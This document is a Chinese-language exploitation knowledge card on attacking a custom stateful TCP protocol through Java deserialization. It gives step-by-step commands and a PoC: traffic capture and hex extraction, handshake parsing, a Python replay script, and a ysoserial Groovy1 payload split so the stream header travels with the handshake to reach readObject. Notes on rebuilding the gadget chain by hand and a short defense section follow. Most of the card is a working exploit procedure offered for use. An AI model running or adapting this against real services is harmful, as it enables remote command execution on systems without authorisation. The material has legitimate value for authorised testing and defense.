---
id: web-java-deser-stateful-protocol-handshake-replay-payload-header-split
title: 自定义多步序列化协议的反序列化利用：pcap 提取十六进制定位 TC_BLOCKDATA 握手与 TC_OBJECT 触发点，Python 复刻握手后把 ysoserial 载荷前 4 字节流头随握手先发、余部在 readObject 处发送
type: scenario
domain: web
path: web/java/deserialization
technique: custom-stateful-protocol-handshake-replay-ysoserial-header-split
tags:
- java
- deserialization
- protocol
- blackbox
- stateful
- tc-blockdata
- ysoserial
- pcap
- tshark
- handshake
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1487
  verified_at: '2026-12-21T22:25:39+08:00'
  notes: 已对照原文及3张配图核对：自定义TCP协议多步序列化握手（hello/协议版本/客户端名 TC_BLOCKDATA）后对请求对象 readObject 的流程、tshark 抽十六进制与 SerializationDumper/jdeserialize 解析步骤、ysoserial Groovy1 载荷前4字节流头随握手先发且余部在触发点发送的做法均与原文一致；握手流程与 Groovy1 链（AnnotationInvocationHandler/ConvertedClosure/MethodClosure）吻合；已中性化抓包与脚本文件名，演示服务端名未入卡；非DoS、不是仅原语；因需演示服务端未独立复现。修正：PoC 中十六进制示例的方向标注已改为原文示例（客户端方向需改筛选端口）
url: /docs/web/java/deserialization/web-java-deser-stateful-protocol-handshake-replay-payload-header-split/
draft: false
kb_aliases:
- 自定义协议 Java 反序列化
- 多步序列化握手利用
- TC_BLOCKDATA 握手后 readObject
- ysoserial 载荷拆分发送
- 序列化流头 AC ED 00 05 先发
- Java 序列化流量复刻
- 抓包复刻序列化协议
---

## 一句话结论

当目标是连接后先做若干步 Java 序列化消息交换（TC_BLOCKDATA 形式的 hello / 协议版本 / 客户端名），最后才对请求对象 `readObject` 的自定义 TCP 协议时：先用 tcpdump 抓包、tshark 抽出十六进制、SerializationDumper/jdeserialize 解析出握手字段与触发对象，再用脚本按抓到的顺序复刻握手；投递 ysoserial 载荷时注意“序列化流头已在握手时发过”——把载荷前 4 字节（AC ED 00 05）放到流开头随握手先发、载荷其余字节在服务端 readObject 的位置发送，即可触发 Groovy1 等 gadget 执行命令。

## 原理

- **同一对象流里的协议消息**：原文抓到的客户端数据形如 `aced0005 7704 f000baaa 7702 0101 73 72 0014 nb.deser.HashRequest …`——`AC ED 00 05` 是 Java 序列化流头，随后是 TC_BLOCKDATA（`0x77`）承载的 hello（4 字节 `f000baaa`）、协议版本（2 字节 `0101`）、客户端名（TC_BLOCKDATA，`00 07 74657374696e67` 即 `'\x00\x07testing'`），最后才是 TC_OBJECT（`0x73`）+ TC_CLASSDESC（`0x72`）的请求对象（示例类 HashRequest，字段 dataToHash、theHash）。
- **触发点位置**：服务端按协议依次读取握手数据，读完客户端名后才读取并反序列化请求对象；反序列化攻击只有在这个位置发送的 TC_OBJECT 才会被 `readObject`，所以要按抓包顺序把前面的消息原样重放。
- **为什么拆载荷的头**：ysoserial 生成的 exp 也以 `AC ED 00 05` 开头，而客户端流的流头在握手第一步已经发过；复刻脚本把载荷前 4 字节当作该流的流头先发，余下字节在请求对象位置发送，拼起来是一条以合法流头开头、中间夹着若干 TC_BLOCKDATA、末尾是 gadget 对象的完整序列化流。
- **先用工具读懂流**：SerializationDumper 适合看十六进制结构（流头/块数据/类描述/字段），jdeserialize 适合还原类声明与实例字段（类名、Serializable 实现、字段名）；两者交叉验证可避免单工具误读。
- **gadget 由 classpath 决定**：示例服务端 classpath 里带 Groovy 库，所以用 ysoserial Groovy1；真实目标需先确认依赖再选链。

## 触发条件

- 目标存在自定义 TCP 协议，且协议中（对网络来的数据）做 Java 原生反序列化；可从流量里的 `AC ED 00 05`/TC_* 结构判断。
- 能抓取正常客户端与服务端之间的流量（原文在本机回环口抓包），或有客户端 jar/脚本可反推握手消息。
- 目标 classpath 有可用 gadget 库（如 Groovy 的 ConvertedClosure/MethodClosure）。
- 网络可达目标端口，且无 JEP290 白名单/签名校验拦截。

## 利用步骤

1. 运行正常客户端连接并抓包：`tcpdump -i lo -n -w serial.pcap 'port 6666'`。
2. tshark 抽十六进制：`tshark -r serial.pcap -T fields -e tcp.srcport -e data -e tcp.dstport -E separator=, | grep -v ',,' | grep '^6666,' | cut -d',' -f2 | tr '\n' ':' | sed s/://g`（该过滤取 6666 源端口方向即服务端回复，取客户端方向改端口号）。
3. SerializationDumper 解析十六进制，读出 STREAM_MAGIC/STREAM_VERSION、TC_BLOCKDATA 长度与内容、TC_OBJECT/TC_CLASSDESC 类名。
4. jdeserialize 交叉验证：把 hex 转 bin（Python `open('rawser.bin','wb').write('aced0005…'.decode('hex'))`），`java -cp jdeserialize.jar org.unsynchronized.jdeserialize rawser.bin`，看类声明（implements java.io.Serializable）与实例字段。
5. 写 Python 脚本按抓包顺序复刻：连接 → 发流头（取 payload 前 4 字节）→ hello 块 → 版本块 → 客户端名块 → 发 payload 余部；原文脚本调用顺序 connect → javaserial → protohello → protoversion → clientname → exploit(payloadfile)。
6. 生成载荷并投递：`java -jar ysoserial-master-v0.0.4-g35bce8f-67.jar Groovy1 'ping 127.0.0.1' > payload_ping_localhost.bin`；`./exploit.py 127.0.0.1 6666 payload_ping_localhost.bin`。
7. 验证：`sudo tcpdump -i lo icmp` 看到目标发出的 ICMP echo request（ping 127.0.0.1）即利用成功。

## PoC

```
# 1) 抓包与抽取十六进制
tcpdump -i lo -n -w serial.pcap 'port 6666'
tshark -r serial.pcap -T fields -e tcp.srcport -e data -e tcp.dstport -E separator=, \
  | grep -v ',,' | grep '^6666,' | cut -d',' -f2 | tr '\n' ':' | sed s/://g
# 原文示例输出（客户端方向的流需把上方 ^6666 改为客户端源端口）：
# aced00057704f000baaa77020101737200146e622e64657365722e4861736852657175657374...

# 2) 结构解析
java -jar SerializationDumper-v1.0.jar aced00057704f000baaa77020101
# STREAM_MAGIC - 0xac ed
# STREAM_VERSION - 0x00 05
#  TC_BLOCKDATA - 0x77  Length - 4 - 0x04  Contents - 0xf000baaa
#  TC_BLOCKDATA - 0x77  Length - 2 - 0x02  Contents - 0x0101
#  TC_OBJECT - 0x73
#   TC_CLASSDESC - 0x72
#    className Length - 20 - 0x00 14  Value - nb.deser.HashRequest - 0x6e622e64657365722e4861736852657175657374

# 3) jdeserialize 交叉验证
python -c "open('rawser.bin','wb').write('aced00057704f000baaa77020146636'.decode('hex'))"
java -cp jdeserialize.jar org.unsynchronized.jdeserialize rawser.bin
#  class nb.deser.HashRequest implements java.io.Serializable {
#   java.lang.String dataToHash;
#   java.lang.String theHash;
#  }

# 4) 客户端名块内容
# TC_BLOCKDATA - 0x77 Length - 9 - 0x09 Contents - 0x000774657374696e67
# '000774657374696e67'.decode('hex')  ->  '\x00\x07testing'

# 5) 生成 Groovy1 载荷并投递（前 4 字节随握手先发、余部在请求对象位置发）
java -jar ysoserial-master-v0.0.4-g35bce8f-67.jar Groovy1 'ping 127.0.0.1' > payload_ping_localhost.bin
./exploit.py 127.0.0.1 6666 payload_ping_localhost.bin
# [*] Connecting / java serialization handshake / protocol specific handshake
# [*] protocol specific version handshake / sending name of connected client / exploiting

# 6) 验证
sudo tcpdump -i lo icmp
# IP localhost > localhost: ICMP echo request ... ICMP echo reply ...
```

## 变体与关联

- 与 [[web-java-deser-blackbox-tc-type-code-serializationdumper-serialbrute-ysoserial-rmi-jmx]] 的分工：该卡是黑盒流量里“找”序列化数据（TC 类型码/类名记号、SerialBrute 自动注入）；本卡已确认协议含反序列化后，复刻状态机握手并在正确位置投递载荷。
- 与 [[web-java-deser-socket-objectinputstream-ysoserial-nc]]（单次 readObject 直接 nc 发 .ser）、[[web-java-deser-custom-length-prefix-serialization-endpoint-discovery]]（Integer 长度前缀 + 序列化 payload）是不同协议形态。
- gadget：原文用 Groovy1，链见 [[web-java-deser-groovy1-annotationinvocationhandler-convertedclosure-methodclosure]]；手工用反射构造同一链（AnnotationInvocationHandler + Proxy Map + ConvertedClosure(MethodClosure(cmd,"execute"))）序列化的字节与 ysoserial 产物 sha256 一致。
- 手工重建思路：先读 ysoserial 对该链的实现，再用反射拿 sun.reflect.annotation.AnnotationInvocationHandler 构造器（setAccessible），newInstance(Override.class, 代理 Map)，ObjectOutputStream 写出即可。

## 检测与防御

- 防御：不要把 ObjectInputStream 直接暴露在协议入口；使用 JEP290 白名单（ObjectInputFilter/resolveClass 白名单）取代黑名单；需要反序列化的数据加签名/HMAC；升级并移除不必要的 gadget 库（如 Groovy 旧版）。
- 检测：流量中同一 TCP 连接出现流头 `AC ED 00 05` 后跟 TC_BLOCKDATA 多次、随后 TC_OBJECT 且类名不在业务白名单；ysoserial 常见类名（AnnotationInvocationHandler、ConvertedClosure、MethodClosure）告警。
- 网络层：非必要不暴露自研序列化协议端口；对异常长连接与非常规类名做审计。
